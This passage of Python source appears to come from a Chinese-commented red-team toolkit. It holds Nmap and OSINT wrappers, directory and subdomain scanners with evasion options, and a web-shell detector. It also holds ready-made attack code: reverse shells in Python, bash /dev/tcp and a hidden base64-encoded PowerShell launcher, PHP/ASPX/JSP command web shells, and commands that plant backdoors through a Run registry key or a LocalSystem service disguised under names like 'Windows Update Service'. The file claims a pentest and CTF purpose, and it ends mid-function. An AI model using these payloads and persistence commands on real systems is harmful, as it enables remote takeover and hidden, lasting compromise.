        self.output_dir.mkdir(parents=True, exist_ok=True)

        if not self._is_nmap_installed():
            raise EnvironmentError("Nmap 未安裝或不在系統 PATH 中。請先安裝 Nmap。")

    def _is_nmap_installed(self) -> bool:
        """檢查系統是否安裝了 Nmap"""
        try:
            subprocess.run(
                ["nmap", "-V"], 
                capture_output=True, 
                check=True,
                text=True
            )
            return True
        except (subprocess.CalledProcessError, FileNotFoundError):
            return False

    def run_scan(self, target: str, profile: str = "default", ports: Optional[str] = None, nmap_options: str = "-sV -sC", nmap_timing_template: str = "T4") -> Dict[str, Any]:
        """
        使用指定的策略執行 Nmap 掃描

        :param target: 目標 IP, 域名, 或 CIDR 範圍
        :param profile: 掃描策略 ('quick', 'default', 'full') - 注意：這會被 nmap_options 覆蓋
        :param ports: 可選，指定掃描的端口 (e.g., '80,443', '1-1000')
        :param nmap_options: 傳遞給 nmap 的額外選項
        :param nmap_timing_template: Nmap 的計時模板 (T0-T5)
        :return: 掃描結果的字典
        """
        self.console.print(f"\n[bold blue]🚀 開始對 {target} 執行 Nmap 掃描...[/bold blue]")
        
        # profile 參數主要是為了向後相容和簡單使用，但優先使用更精確的 nmap_options
        if profile == 'quick' and nmap_options == "-sV -sC":
             scan_args = "-F" # 快速掃描 (前100個端口)
        elif profile == 'full' and nmap_options == "-sV -sC":
            scan_args = "-p-" # 完整掃描 (所有TCP端口)
        else:
            scan_args = nmap_options

        scan_args += f" -{nmap_timing_template}"
        
        if ports:
            scan_args += f" -p {ports}"

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        # 將主機名中的非法字符替換掉
        safe_target_name = target.replace('/', '_').replace(':', '_')
        output_file = self.output_dir / f"nmap_{safe_target_name}_{timestamp}.xml"
        
        command = ["nmap"] + scan_args.split() + [target, "-oX", str(output_file)]

        try:
            self.console.print(f"[dim]執行命令: {' '.join(command)}[/dim]")
            subprocess.run(
                command,
                check=True,
                capture_output=True,
                text=True
            )
            
            self.console.print(f"[green]✅ 掃描完成。結果已保存至: {output_file}[/green]")
            return self._parse_nmap_xml(output_file)
            
        except FileNotFoundError:
            self.console.print("[bold red]❌ 錯誤: Nmap 未找到。請確認已安裝並在系統PATH中。[/bold red]")
            return {}
        except subprocess.CalledProcessError as e:
            self.console.print(f"[bold red]❌ Nmap 掃描失敗 (返回碼 {e.returncode}):[/bold red]")
            self.console.print(f"[red]{e.stderr}[/red]")
            return {}
        except Exception as e:
            self.console.print(f"[bold red]❌ 執行掃描時發生未知錯誤: {e}[/bold red]")
            return {}

    def _parse_nmap_xml(self, xml_file: Path) -> Dict[str, Any]:
        """
        解析 Nmap XML 輸出文件

        :param xml_file: Nmap XML 文件的路徑
        :return: 結構化的掃描結果字典
        """
        try:
            tree = ET.parse(xml_file)
            root = tree.getroot()
            
            results = {'hosts': []}
            
            for host in root.findall('host'):
                host_info = {
                    'address': host.find('address').get('addr'),
                    'hostname': host.find('hostnames/hostname').get('name') if host.find('hostnames/hostname') is not None else '',
                    'state': host.find('status').get('state'),
                    'ports': []
                }
                
                for port in host.findall('ports/port'):
                    service = port.find('service')
                    port_info = {
                        'protocol': port.get('protocol'),
                        'port_id': port.get('portid'),
                        'state': port.find('state').get('state'),
                        'service': service.get('name') if service is not None else 'unknown',
                        'product': service.get('product') if service is not None else '',
                        'version': service.get('version') if service is not None else '',
                        'extrainfo': service.get('extrainfo') if service is not None else ''
                    }
                    if port_info['version'] and port_info['product']:
                        port_info['version'] = f"{port_info['product']} {port_info['version']}"

                    host_info['ports'].append(port_info)
                
                results['hosts'].append(host_info)
                
            return results
        except ET.ParseError as e:
            self.console.print(f"[red]❌ 解析 Nmap XML 文件失敗: {e}[/red]")
            return {}
        except Exception as e:
            self.console.print(f"[red]❌ 解析掃描結果時發生未知錯誤: {e}[/red]")
            return {}

class OSINTAnalyzer:
    """
    公開來源情報分析器 v1.0
    專注於被動信息收集
    """
    def __init__(self):
        self.console = Console()

    def get_whois_info(self, domain: str) -> Optional[Dict[str, Any]]:
        """
        獲取並解析指定域名的 Whois 信息。

        :param domain: 目標域名
        :return: 包含 Whois 信息的字典，或在失敗時返回 None
        """
        self.console.print(f"\n[bold blue]🔍 正在查詢 {domain} 的 Whois 信息...[/bold blue]")
        try:
            import whois
            w = whois.whois(domain)
            
            # 將 datetime 對象轉換為字串以利於顯示
            for key, value in w.items():
                if isinstance(value, list):
                    w[key] = [str(item) for item in value]
                elif isinstance(value, datetime):
                    w[key] = str(value)
            
            if not w.domain_name:
                self.console.print(f"[yellow]⚠️ 未找到 {domain} 的 Whois 記錄。可能是新域名或受隱私保護。[/yellow]")
                return None
            
            self.console.print(f"[green]✅ Whois 信息查詢成功。[/green]")
            return dict(w)
        except ImportError:
            self.console.print("[bold red]❌ 錯誤: `python-whois` 模組未安裝。請執行 `pip install python-whois`。[/bold red]")
            return None
        except Exception as e:
            self.console.print(f"[bold red]❌ Whois 查詢失敗: {e}[/bold red]")
            return None

    def get_dns_records(self, domain: str) -> Optional[Dict[str, List[str]]]:
        """
        查詢指定域名的核心 DNS 記錄。

        :param domain: 目標域名
        :return: 包含各類 DNS 記錄的字典，或在失敗時返回 None
        """
        self.console.print(f"\n[bold blue]🔍 正在查詢 {domain} 的 DNS 記錄...[/bold blue]")
        try:
            import dns.resolver
            
            record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA']
            results = {key: [] for key in record_types}
            
            for r_type in record_types:
                try:
                    answers = dns.resolver.resolve(domain, r_type)
                    for rdata in answers:
                        results[r_type].append(str(rdata))
                except (dns.resolver.NoAnswer, dns.resolver.NXDOMAIN):
                    continue # 沒有該類型的記錄或域名不存在
            
            self.console.print(f"[green]✅ DNS 記錄查詢成功。[/green]")
            return results
        except ImportError:
            self.console.print("[bold red]❌ 錯誤: `dnspython` 模組未安裝。請執行 `pip install dnspython`。[/bold red]")
            return None
        except Exception as e:
            self.console.print(f"[bold red]❌ DNS 查詢失敗: {e}[/bold red]")
            return None

    def get_ssl_cert_info(self, domain: str) -> Optional[Dict[str, Any]]:
        """
        獲取並解析遠程主機的 SSL/TLS 憑證信息。

        :param domain: 目標域名或主機
        :return: 包含憑證信息的字典，或在失敗時返回 None
        """
        self.console.print(f"\n[bold blue]🔍 正在獲取 {domain}:443 的 SSL 憑證信息...[/bold blue]")
        try:
            import ssl
            context = ssl.create_default_context()
            with socket.create_connection((domain, 443), timeout=5) as sock:
                with context.wrap_socket(sock, server_hostname=domain) as ssock:
                    cert = ssock.getpeercert()
            
            if not cert:
                self.console.print(f"[yellow]⚠️ {domain} 未提供 SSL 憑證。[/yellow]")
                return None

            # 格式化輸出
            cert_info = {
                'subject': dict(x[0] for x in cert.get('subject', [])),
                'issuer': dict(x[0] for x in cert.get('issuer', [])),
                'version': cert.get('version'),
                'serial_number': cert.get('serialNumber'),
                'valid_from': cert.get('notBefore'),
                'valid_until': cert.get('notAfter'),
                'subject_alt_name': [item for t, item in cert.get('subjectAltName', [])]
            }
            self.console.print(f"[green]✅ SSL 憑證信息獲取成功。[/green]")
            return cert_info
        except ImportError:
            # 雖然 ssl 是標準庫，但以防萬一
            self.console.print("[bold red]❌ 錯誤: `ssl` 模組無法加載。[/bold red]")
            return None
        except (socket.gaierror, socket.timeout, ConnectionRefusedError) as e:
            self.console.print(f"[bold red]❌ 無法連接到 {domain}:443: {e}[/bold red]")
            return None
        except ssl.SSLCertVerificationError as e:
             self.console.print(f"[bold red]❌ {domain} 的憑證驗證失敗: {e.reason}[/bold red]")
             return None
        except Exception as e:
            self.console.print(f"[bold red]❌ 獲取 SSL 憑證時發生未知錯誤: {e}[/bold red]")
            return None

class PayloadGenerator:
    """
    攻擊荷載生成器 v1.0
    為合法的滲透測試和 CTF 比賽生成常見的 Payload。
    """
    def __init__(self):
        self.console = Console()

    def generate_reverse_shell(self, lhost: str, lport: int, shell_type: str = 'python') -> Dict[str, str]:
        """
        生成一個反向 Shell Payload。

        :param lhost: 監聽主機 IP
        :param lport: 監聽端口
        :param shell_type: shell 類型 ('python', 'bash', 'powershell')
        :return: 包含 payload 和執行命令的字典
        """
        self.console.print(f"\n[bold blue]🔥 正在生成 {shell_type} 反向 Shell Payload... (LHOST={lhost}, LPORT={lport})[/bold blue]")
        
        payloads = {
            'python': f"""python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'""",
            'bash': f"""/bin/bash -i >& /dev/tcp/{lhost}/{lport} 0>&1""",
            'powershell': f"""$client = New-Object System.Net.Sockets.TCPClient("{lhost}",{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"""
        }

        payload = payloads.get(shell_type)
        if not payload:
            raise ValueError(f"不支援的 Shell 類型: {shell_type}")

        # 對於 PowerShell，通常需要進行 base64 編碼以利於執行
        if shell_type == 'powershell':
            encoded_payload = base64.b64encode(payload.encode('utf-16le')).decode()
            command = f"powershell.exe -nop -w hidden -enc {encoded_payload}"
        else:
            command = payload

        self.console.print(f"[green]✅ Payload 生成成功。[/green]")
        return {'payload': payload, 'command': command}

    def generate_web_shell(self, shell_type: str = 'php') -> Dict[str, str]:
        """
        生成一個簡單的 Web Shell。

        :param shell_type: Web Shell 類型 ('php', 'aspx', 'jsp')
        :return: 包含 shell 內容和建議檔名的字典
        """
        self.console.print(f"\n[bold blue]🔥 正在生成 {shell_type.upper()} Web Shell...[/bold blue]")
        
        shells = {
            'php': "<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; $cmd = ($_REQUEST['cmd']); system($cmd); echo '</pre>'; die; }?>",
            'aspx': '<%@ Page Language="C#" %><%@ Import Namespace="System.Diagnostics" %><script Runat="server">void Page_Load(object sender, EventArgs e){if (Request["cmd"] != null){Process p = new Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["cmd"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write("<pre>"+p.StandardOutput.ReadToEnd()+"</pre>");}}</script>',
            'jsp': '<%@ page import="java.io.*" %><% if (request.getParameter("cmd") != null) { Process p = Runtime.getRuntime().exec(request.getParameter("cmd")); DataInputStream dis = new DataInputStream(p.getInputStream()); String line = null; while ((line = dis.readLine()) != null) { out.println(line); } } %>'
        }
        
        shell_code = shells.get(shell_type)
        if not shell_code:
            raise ValueError(f"不支援的 Web Shell 類型: {shell_type}")

        filename = f"shell.{shell_type}"
        self.console.print(f"[green]✅ Web Shell 生成成功。建議檔名: {filename}[/green]")
        return {'shell_code': shell_code, 'filename': filename}

class PoCManager:
    """
    Proof of Concept (PoC) 管理器 v1.0
    負責註冊、管理和查找 PoC 腳本。
    """
    def __init__(self, pocs_dir: str = "pocs"):
        self.console = Console()
        self.pocs_path = Path(pocs_dir)
        self.registry_file = self.pocs_path / "registry.json"
        self._ensure_registry_exists()

    def _ensure_registry_exists(self):
        """確保 PoC 目錄和註冊文件存在。"""
        try:
            self.pocs_path.mkdir(exist_ok=True)
            if not self.registry_file.exists():
                self.registry_file.write_text(json.dumps({}))
        except OSError as e:
            self.console.print(f"[bold red]❌ 無法創建 PoC 目錄或註冊文件: {e}[/bold red]")
            raise

    def _read_registry(self) -> Dict[str, Any]:
        """讀取註冊文件內容。"""
        try:
            return json.loads(self.registry_file.read_text())
        except (json.JSONDecodeError, FileNotFoundError) as e:
            self.console.print(f"[bold red]❌ 讀取 PoC 註冊文件失敗: {e}[/bold red]")
            return {}

    def _write_registry(self, data: Dict[str, Any]):
        """將數據寫入註冊文件。"""
        try:
            self.registry_file.write_text(json.dumps(data, indent=2))
            return True
        except OSError as e:
            self.console.print(f"[bold red]❌ 寫入 PoC 註冊文件失敗: {e}[/bold red]")
            return False

    def register_poc(self, name: str, script_path: str, description: str = "") -> bool:
        """
        註冊一個新的 PoC 腳本。

        :param name: PoC 的簡短名稱
        :param script_path: PoC 腳本的相對路徑
        :param description: PoC 的簡短描述
        :return: 註冊成功返回 True，否則返回 False
        """
        script_file = Path(script_path)
        if not script_file.exists():
            self.console.print(f"[bold red]❌ 錯誤: 腳本文件不存在於 '{script_path}'[/bold red]")
            return False

        registry = self._read_registry()
        if name in registry:
            self.console.print(f"[yellow]⚠️  警告: 名為 '{name}' 的 PoC 已存在。將會覆蓋。[/yellow]")
        
        registry[name] = {
            "path": script_path,
            "description": description,
            "registered_at": datetime.now().isoformat()
        }

        if self._write_registry(registry):
            self.console.print(f"[green]✅ PoC '{name}' 已成功註冊。[/green]")
            return True
        return False

    def list_pocs(self) -> Dict[str, Any]:
        """列出所有已註冊的 PoC。"""
        return self._read_registry()

    def get_poc_path(self, name: str) -> Optional[str]:
        """
        根據名稱獲取 PoC 腳本的路徑。

        :param name: PoC 的名稱
        :return: 腳本路徑字串，如果未找到則返回 None
        """
        registry = self._read_registry()
        poc = registry.get(name)
        if poc:
            return poc.get("path")
        self.console.print(f"[bold red]❌ 錯誤: 未找到名為 '{name}' 的 PoC。[/bold red]")
        return None

class WebAnalyzer:
    """Web應用分析器 v2.0"""

    def __init__(self):
        """初始化分析器"""
        self.console = Console()
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:107.0) Gecko/20100101 Firefox/107.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15",
        ]

    def _get_session(self, random_user_agent: bool = False) -> requests.Session:
        """根據需要創建一個帶有特定 User-Agent 的 requests session。"""
        try:
            import requests
        except ImportError:
            raise EnvironmentError("Requests 模組未安裝。請執行 `pip install requests`。")
            
        session = requests.Session()
        user_agent = random.choice(self.user_agents) if random_user_agent else self.user_agents[0]
        session.headers.update({'User-Agent': user_agent})
        return session

    def bruteforce_directories(self, base_url: str, **kwargs) -> List[Dict[str, Any]]:
        """
        對指定的 URL 執行目錄爆破。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 5)

        # 在真實場景中，應使用文件加載
        common_dirs = [
            'admin', 'backup', 'conf', 'db', 'files', 'images', 'includes', 'js', 'css',
            'logs', 'temp', 'tmp', 'upload', 'uploads', 'vendor', 'api', 'rest', 'graphql',
            'swagger', 'docs', '.git', '.svn', 'config', 'phpmyadmin', 'test', 'dev'
        ]
        
        found_dirs = []
        self.console.print(f"\n[bold yellow]🔍 開始對 {base_url} 進行目錄爆破...[/bold yellow]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_dir(dir_path: str):
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))

                session = self._get_session(random_user_agent)
                url = f"{base_url.rstrip('/')}/{dir_path}"
                response = session.get(url, timeout=timeout_s, allow_redirects=False)
                if response.status_code in [200, 301, 302, 403]:
                    result = {
                        'url': url,
                        'status': response.status_code,
                        'size': len(response.content)
                    }
                    self.console.print(f"[green]✅ 發現: {result['url']} (狀態: {result['status']}, 大小: {result['size']} B)[/green]")
                    return result
            except requests.RequestException:
                pass
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_dir = {executor.submit(check_dir, directory): directory for directory in common_dirs}
            for future in concurrent.futures.as_completed(future_to_dir):
                result = future.result()
                if result:
                    found_dirs.append(result)
                    
        self.console.print(f"[bold green]⏹️  目錄爆破完成。發現 {len(found_dirs)} 個有效路徑。[/bold green]")
        return found_dirs

    def enumerate_subdomains(self, domain: str, **kwargs) -> List[Dict[str, Any]]:
        """
        對指定域名執行子網域列舉。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 3)
        
        # 在真實場景中，應使用文件加載
        common_subdomains = [
            'www', 'mail', 'ftp', 'admin', 'blog', 'dev', 'test', 'staging', 'api', 'cdn',
            'static', 'img', 'images', 'media', 'support', 'docs', 'wiki', 'forum', 'vpn', 'portal'
        ]
        
        found_subdomains = []
        self.console.print(f"\n[bold cyan]🔍 開始對 {domain} 進行子網域列舉...[/bold cyan]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_subdomain(sub: str):
            full_domain = f"{sub}.{domain}"
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))

                # 簡單的 DNS 解析檢查
                socket.gethostbyname(full_domain)
                
                # 嘗試 HTTP 連接以獲取標題
                try:
                    session = self._get_session(random_user_agent)
                    response = session.get(f"http://{full_domain}", timeout=timeout_s)
                    title = self._extract_title(response.text)
                except requests.RequestException:
                    title = "無法連接"

                result = {'subdomain': full_domain, 'title': title}
                self.console.print(f"[green]✅ 發現: {result['subdomain']} (標題: {result['title']})[/green]")
                return result

            except socket.gaierror:
                pass # 解析失敗，子網域不存在
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_sub = {executor.submit(check_subdomain, sub): sub for sub in common_subdomains}
            for future in concurrent.futures.as_completed(future_to_sub):
                result = future.result()
                if result:
                    found_subdomains.append(result)

        self.console.print(f"[bold green]⏹️  子網域列舉完成。發現 {len(found_subdomains)} 個子網域。[/bold green]")
        return found_subdomains

    def _extract_title(self, html_content: str) -> str:
        """從 HTML 內容中提取標題"""
        if not BeautifulSoup:
            return 'N/A (bs4 未安裝)'
        try:
            soup = BeautifulSoup(html_content, 'html.parser')
            title = soup.find('title')
            return title.text.strip() if title else '無標題'
        except Exception:
            return '無法解析標題'
            
    def find_admin_panels(self, base_url: str, **kwargs) -> List[Dict[str, Any]]:
        """
        掃描常見的管理後臺路徑。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 5)

        # 在真實場景中，應使用更全面的文件
        admin_paths = [
            'admin', 'administrator', 'admin.php', 'admin.asp', 'admin.jsp',
            'wp-admin', 'phpmyadmin', 'pma', 'cpanel', 'webadmin', 'login'
        ]
        
        found_panels = []
        self.console.print(f"\n[bold magenta]🔍 開始對 {base_url} 進行後臺路徑掃描...[/bold magenta]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_path(path: str):
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))
                
                session = self._get_session(random_user_agent)
                url = urljoin(base_url, path)
                response = session.get(url, timeout=timeout_s, allow_redirects=False)
                # 成功訪問 (200) 或重定向 (301, 302) 通常都意味著路徑存在
                if response.status_code in [200, 301, 302]:
                    result = {
                        'url': url,
                        'status': response.status_code,
                        'title': self._extract_title(response.text)
                    }
                    self.console.print(f"[green]✅ 發現潛在後臺: {url} (狀態: {result['status']})[/green]")
                    return result
            except requests.RequestException:
                pass
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_path = {executor.submit(check_path, path): path for path in admin_paths}
            for future in concurrent.futures.as_completed(future_to_path):
                result = future.result()
                if result:
                    found_panels.append(result)
                    
        self.console.print(f"[bold green]⏹️  後臺路徑掃描完成。發現 {len(found_panels)} 個潛在後臺。[/bold green]")
        return found_panels

    def extract_sensitive_info(self, url: str) -> Dict[str, List[str]]:
        """
        從單個 URL 的響應內容中提取敏感信息。

        :param url: 目標 URL
        :return: 包含各類敏感信息的字典
        """
        self.console.print(f"\n[bold yellow]🔍 開始從 {url} 提取敏感資訊...[/bold yellow]")
        info = {
            'emails': [],
            'phones': [],
            'comments': [],
            'potential_keys': []
        }
        try:
            session = self._get_session() # 這裡可以使用預設 User-Agent
            response = session.get(url, timeout=10)
            if response.status_code != 200:
                self.console.print(f"[yellow]⚠️ 無法訪問 {url} (狀態碼: {response.status_code})[/yellow]")
                return info

            content = response.text
            
            # 提取電子郵件
            info['emails'] = list(set(re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', content)))
            
            # 提取電話號碼 (簡單正則)
            info['phones'] = list(set(re.findall(r'(\d{3}[-\.\s]??\d{3}[-\.\s]??\d{4}|\(\d{3}\)\s*\d{3}[-\.\s]??\d{4}|\d{10,11})', content)))

            # 提取 HTML/JS 註釋
            info['comments'] = re.findall(r'(<!--.*?-->|//.*?$|/\*.*?\*/)', content, re.DOTALL | re.MULTILINE)

            # 提取看起來像 API Key 或密碼的東西 (高熵長字串)
            info['potential_keys'] = list(set(re.findall(r'[a-zA-Z0-9/+]{20,}', content)))

            self.console.print(f"[green]✅ 資訊提取完成。[/green]")
            
        except requests.RequestException as e:
            self.console.print(f"[red]❌ 提取資訊時發生錯誤: {e}[/red]")
        
        return info

    def detect_web_shells(self, base_url: str, **kwargs) -> List[Dict[str, Any]]:
        """
        掃描並檢測目標網站上是否存在已知的 Web Shell。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 5)

        # 在真實場景中，應使用更全面的文件
        shell_paths = [
            'shell.php', 'cmd.php', 'backdoor.php', 'r57.php', 'c99.php',
            'b374k.php', 'webshell.php', 'shell.asp', 'cmd.asp', 'shell.jsp'
        ]
        
        # 簡單但有效的 Web Shell 內容特徵
        shell_signatures = [
            'system(', 'exec(', 'shell_exec(', 'passthru(', 'eval(', 'base64_decode('
        ]

        found_shells = []
        self.console.print(f"\n[bold red]🔍 開始對 {base_url} 進行 Web Shell 掃描...[/bold red]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_shell(path: str):
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))

                session = self._get_session(random_user_agent)
                url = urljoin(base_url, path)
                response = session.get(url, timeout=timeout_s)
                if response.status_code == 200:
                    content = response.text.lower()
                    for signature in shell_signatures:
                        if signature in content:
                            result = {
                                'url': url,
                                'signature_found': signature,
                                'status': response.status_code
                            }
                            self.console.print(f"[red]🚨 發現潛在 Web Shell: {url} (特徵: {signature})[/red]")
                            return result
            except requests.RequestException:
                pass
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_path = {executor.submit(check_shell, path): path for path in shell_paths}
            for future in concurrent.futures.as_completed(future_to_path):
                result = future.result()
                if result:
                    found_shells.append(result)
                    
        self.console.print(f"[bold green]⏹️  Web Shell 掃描完成。發現 {len(found_shells)} 個潛在目標。[/bold green]")
        return found_shells

    def analyze_target(self, url):
        """分析Web目標的基礎信息 (例如 Headers)"""
        results = []
        
        try:
            import requests
            
            console.print(f"[blue]🔍 分析Web應用: {url}[/blue]")
            
            # 基本HTTP請求
            response = requests.get(url, timeout=10)
            
            # 分析響應頭
            headers_analysis = self._analyze_headers(response.headers)
            results.extend(headers_analysis)
            
            # 分析響應內容
            content_analysis = self._analyze_content(response.text)
            results.extend(content_analysis)
            
        except Exception as e:
            console.print(f"[red]❌ Web分析錯誤: {str(e)}[/red]")
        
        return results
    
    def _analyze_headers(self, headers):
        """分析HTTP頭"""
        findings = []
        
        # 檢查安全頭
        security_headers = {
            'X-Frame-Options': 'Clickjacking protection missing',
            'X-Content-Type-Options': 'MIME type sniffing protection missing',
            'X-XSS-Protection': 'XSS protection missing',
            'Strict-Transport-Security': 'HSTS missing',
            'Content-Security-Policy': 'CSP missing'
        }
        
        for header, description in security_headers.items():
            if header not in headers:
                findings.append({
                    'finding': description,
                    'risk_level': 'Medium',
                    'category': 'Security Headers',
                    'timestamp': datetime.now().isoformat()
                })
        
        # 檢查服務器信息洩露
        if 'Server' in headers:
            findings.append({
                'finding': f'Server information disclosed: {headers["Server"]}',
                'risk_level': 'Low',
                'category': 'Information Disclosure',
                'timestamp': datetime.now().isoformat()
            })
        
        return findings
    
    def _analyze_content(self, content):
        """分析頁面內容"""
        findings = []
        
        # 檢查常見漏洞模式
        if 'sql' in content.lower() and 'error' in content.lower():
            findings.append({
                'finding': 'Possible SQL error message detected',
                'risk_level': 'High',
                'category': 'SQL Injection',
                'timestamp': datetime.now().isoformat()
            })
        
        if '<script>' in content.lower():
            findings.append({
                'finding': 'Inline JavaScript detected',
                'risk_level': 'Low',
                'category': 'Code Analysis',
                'timestamp': datetime.now().isoformat()
            })
        
        return findings

class CredentialManager:
    """憑證管理器"""
    
    def __init__(self):
        self.credentials = {}
    
    def add_credential(self, target, username, password, service):
        """添加憑證"""
        if target not in self.credentials:
            self.credentials[target] = []
        
        self.credentials[target].append({
            'username': username,
            'password': password,
            'service': service,
            'timestamp': datetime.now().isoformat()
        })

class EvidenceCollector:
    """證據收集器"""
    
    def __init__(self):
        self.evidence_dir = "evidence"
        if not os.path.exists(self.evidence_dir):
            os.makedirs(self.evidence_dir)
    
    def collect_screenshot(self, description):
        """收集截圖"""
        # 實際實現需要pillow或其他截圖庫
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        filename = f"screenshot_{timestamp}.png"
        
        console.print(f"[blue]📸 截圖保存: {filename}[/blue]")
        return filename
    
    def collect_file(self, source_path, description):
        """收集文件"""
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        filename = f"evidence_{timestamp}_{os.path.basename(source_path)}"
        
        # 複製文件到證據目錄
        console.print(f"[blue]📁 文件收集: {filename}[/blue]")
        return filename

class ReportGenerator:
    """報告生成器"""
    
    def generate_html_report(self, data):
        """生成HTML報告"""
        html_template = """
        <!DOCTYPE html>
        <html>
        <head>
            <title>CRTO紅隊測試報告</title>
            <meta charset="UTF-8">
            <style>
                body { font-family: Arial, sans-serif; margin: 20px; }
                .header { background: #2c3e50; color: white; padding: 20px; }
                .summary { background: #ecf0f1; padding: 15px; margin: 20px 0; }
                .finding { margin: 10px 0; padding: 10px; border-left: 4px solid #3498db; }
                .high { border-color: #e74c3c; }
                .medium { border-color: #f39c12; }
                .low { border-color: #27ae60; }
            </style>
        </head>
        <body>
            <div class="header">
                <h1>🎯 CRTO紅隊測試報告</h1>
                <p>生成時間: {timestamp}</p>
            </div>
            <div class="summary">
                <h2>測試摘要</h2>
                <p>總發現: {total_findings}</p>
                <p>測試目標: {targets_tested}</p>
                <p>測試時長: {duration}</p>
            </div>
            <div class="findings">
                <h2>發現詳情</h2>
                {findings_html}
            </div>
        </body>
        </html>
        """
        
        # 實際實現會填入真實數據
        return html_template

class PersistenceManager:
    """
    v1.0: 提供在目標系統上建立持久化後門的方法。
    """
    def __init__(self):
        """初始化持久化管理器。"""
        self.console = Console()

    def add_registry_run_key(self, key_name: str, command: str) -> str:
        """
        生成一個 PowerShell 指令，該指令會在 HKEY_CURRENT_USER 的 Run 鍵中新增一個條目以實現持久化。

        Args:
            key_name: 要在登錄檔中建立的鍵名 (例如 "Windows Update Service")。
            command: 當使用者登入時要執行的完整命令字串。

        Returns:
            一個可以直接在目標 PowerShell 中執行的命令字串。
        """
        # 對雙引號進行轉義，以確保命令可以被正確地包含在 PowerShell 的字串中
        escaped_command = command.replace('"', '`"')
        
        ps_command = f'Set-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name "{key_name}" -Value "{escaped_command}"'
        
        self.console.print(f"[bold green]✅ 已生成登錄檔持久化指令。[/bold green]")
        self.console.print(f"   [dim]鍵名:[/dim] {key_name}")
        self.console.print(f"   [dim]命令:[/dim] {command}")
        self.console.print(f"   [dim]執行此 PowerShell 指令會將後門添加到目前使用者的 Run Key 中。[/dim]")
        return ps_command

    def get_create_service_cmd(self, service_name: str, display_name: str, bin_path: str) -> str:
        """
        生成用於建立惡意服務的 `sc.exe` 指令。

        Args:
            service_name: 服務的內部名稱 (例如, "SysCoreSvc")。
            display_name: 在服務管理器中顯示的名稱 (例如, "System Core Service")。
            bin_path: 指向惡意執行檔的完整路徑。

        Returns:
            完整的 sc.exe create 指令。
        """
        command = (
            f'sc.exe create "{service_name}" displayName= "{display_name}" binPath= "{bin_path}" '
            'start= "auto" obj= "LocalSystem"'
        )
